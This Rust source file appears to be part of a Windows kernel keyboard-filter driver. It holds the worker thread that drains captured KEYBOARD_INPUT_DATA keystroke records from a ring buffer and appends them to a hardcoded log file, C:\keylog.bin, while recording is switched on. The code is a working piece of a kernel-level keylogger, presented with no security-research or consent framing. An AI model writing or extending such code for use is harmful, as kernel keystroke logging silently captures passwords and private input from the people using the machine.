// Worker thread — drains the ring buffer and writes records to disk.
//
// Runs at PASSIVE_LEVEL throughout. It is the only place file I/O is allowed:
// the read-completion routine pushes into the ring buffer (possibly at
// DISPATCH_LEVEL) and signals G_WORKER_EVENT; this thread wakes, drains, and
// calls ZwWriteFile.
//
// Lifecycle: opens the log file lazily on the first wake while G_RECORDING is
// true. Closes and reopens (truncate-or-append behavior) on each STOP/START
// cycle as configured. On G_STOP_EVENT (DriverUnload), drains remaining data,
// closes, and exits via PsTerminateSystemThread.

use core::mem::MaybeUninit;
use core::ptr;
use core::sync::atomic::Ordering;

use wdk_sys::{
    ntddk::*,
    *,
};

use crate::ring_buffer::RingBuffer;
use crate::wdm::KEYBOARD_INPUT_DATA;
use crate::{G_RECORDING, G_RING, G_STOP_EVENT, G_WORKER_EVENT};

// Hardcoded log path in NT namespace. `\??\` prefix maps to the per-session
// DOS device namespace, so `\??\C:\keylog.bin` == `C:\keylog.bin` in usermode.
const LOG_PATH: &[u16] = &{
    const S: &str = r"\??\C:\keylog.bin";
    let bytes = S.as_bytes();
    let mut out = [0u16; 17];
    let mut i = 0;
    while i < bytes.len() {
        out[i] = bytes[i] as u16;
        i += 1;
    }
    out
};

/// Drain batch size — bounded to keep stack usage modest. Each
/// KEYBOARD_INPUT_DATA is 11 bytes (padded to 12), so 256 entries ≈ 3 KiB.
const DRAIN_BATCH: usize = 256;

pub unsafe extern "C" fn worker_thread(_context: *mut core::ffi::c_void) {
    let mut log_handle: HANDLE = ptr::null_mut();

    let mut wait_objects: [PVOID; 2] = [
        ptr::addr_of_mut!(G_WORKER_EVENT) as PVOID,
        ptr::addr_of_mut!(G_STOP_EVENT) as PVOID,
    ];

    let mut scratch: [MaybeUninit<KEYBOARD_INPUT_DATA>; DRAIN_BATCH] =
        [MaybeUninit::uninit(); DRAIN_BATCH];

    loop {
        // Wait for either: data available (worker event) OR shutdown (stop event).
        let status = KeWaitForMultipleObjects(
            wait_objects.len() as u32,
            wait_objects.as_mut_ptr(),
            _WAIT_TYPE::WaitAny,
            _KWAIT_REASON::Executive,
            _MODE::KernelMode as i8,
            FALSE as u8,
            ptr::null_mut(),
            ptr::null_mut(),
        );

        // STATUS_WAIT_1 (= 1) means stop event. Drain remaining and exit.
        let stop_requested = status == STATUS_WAIT_1;

        // (Re)open log file if recording started and we don't have it open.
        if log_handle.is_null() && G_RECORDING.load(Ordering::Acquire) {
            log_handle = open_log_file();
        }

        // Drain the ring buffer in batches.
        let ring = G_RING.load(Ordering::Acquire);
        if !ring.is_null() {
            drain_to_disk(&mut *ring, log_handle, &mut scratch);
        }

        // If recording was just stopped, close the file so the next START
        // reopens fresh (still appending — see open_log_file).
        if !G_RECORDING.load(Ordering::Acquire) && !log_handle.is_null() {
            ZwClose(log_handle);
            log_handle = ptr::null_mut();
        }

        if stop_requested {
            break;
        }
    }

    if !log_handle.is_null() {
        ZwClose(log_handle);
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

unsafe fn open_log_file() -> HANDLE {
    let mut path = UNICODE_STRING {
        Length: (LOG_PATH.len() * 2) as u16,
        MaximumLength: (LOG_PATH.len() * 2) as u16,
        Buffer: LOG_PATH.as_ptr() as *mut u16,
    };

    let mut oa: OBJECT_ATTRIBUTES = core::mem::zeroed();
    oa.Length = core::mem::size_of::<OBJECT_ATTRIBUTES>() as u32;
    oa.ObjectName = &mut path;
    oa.Attributes = OBJ_KERNEL_HANDLE | OBJ_CASE_INSENSITIVE;

    let mut io_status: IO_STATUS_BLOCK = core::mem::zeroed();
    let mut handle: HANDLE = ptr::null_mut();

    let status = ZwCreateFile(
        &mut handle,
        FILE_APPEND_DATA | SYNCHRONIZE,
        &mut oa,
        &mut io_status,
        ptr::null_mut(),                                 // AllocationSize
        FILE_ATTRIBUTE_NORMAL,
        FILE_SHARE_READ,                                 // allow tail-readers
        FILE_OPEN_IF,                                    // create or open
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE,
        ptr::null_mut(),
        0,
    );

    if !crate::nt_success(status) {
        ptr::null_mut()
    } else {
        handle
    }
}

unsafe fn drain_to_disk(
    ring: &mut RingBuffer,
    handle: HANDLE,
    scratch: &mut [MaybeUninit<KEYBOARD_INPUT_DATA>; DRAIN_BATCH],
) {
    if handle.is_null() {
        // No file open (e.g., recording stopped) — just drop drained data.
        // Drain anyway so the buffer doesn't stay full and starve future writes.
        loop {
            let n = ring.drain(scratch);
            if n == 0 { break; }
        }
        return;
    }

    loop {
        let n = ring.drain(scratch);
        if n == 0 {
            break;
        }
        let bytes = n * core::mem::size_of::<KEYBOARD_INPUT_DATA>();
        let mut io: IO_STATUS_BLOCK = core::mem::zeroed();
        let _ = ZwWriteFile(
            handle,
            ptr::null_mut(),                          // Event
            None, ptr::null_mut(),                    // ApcRoutine, ApcContext
            &mut io,
            scratch.as_mut_ptr() as PVOID,
            bytes as u32,
            ptr::null_mut(),                          // ByteOffset (append mode)
            ptr::null_mut(),                          // Key
        );
        // Best-effort: ignore write failures (disk full, etc.). A production
        // build should track failure counts and surface them via a future
        // GET_STATS IOCTL. Don't BSOD because the disk filled up.
    }
}
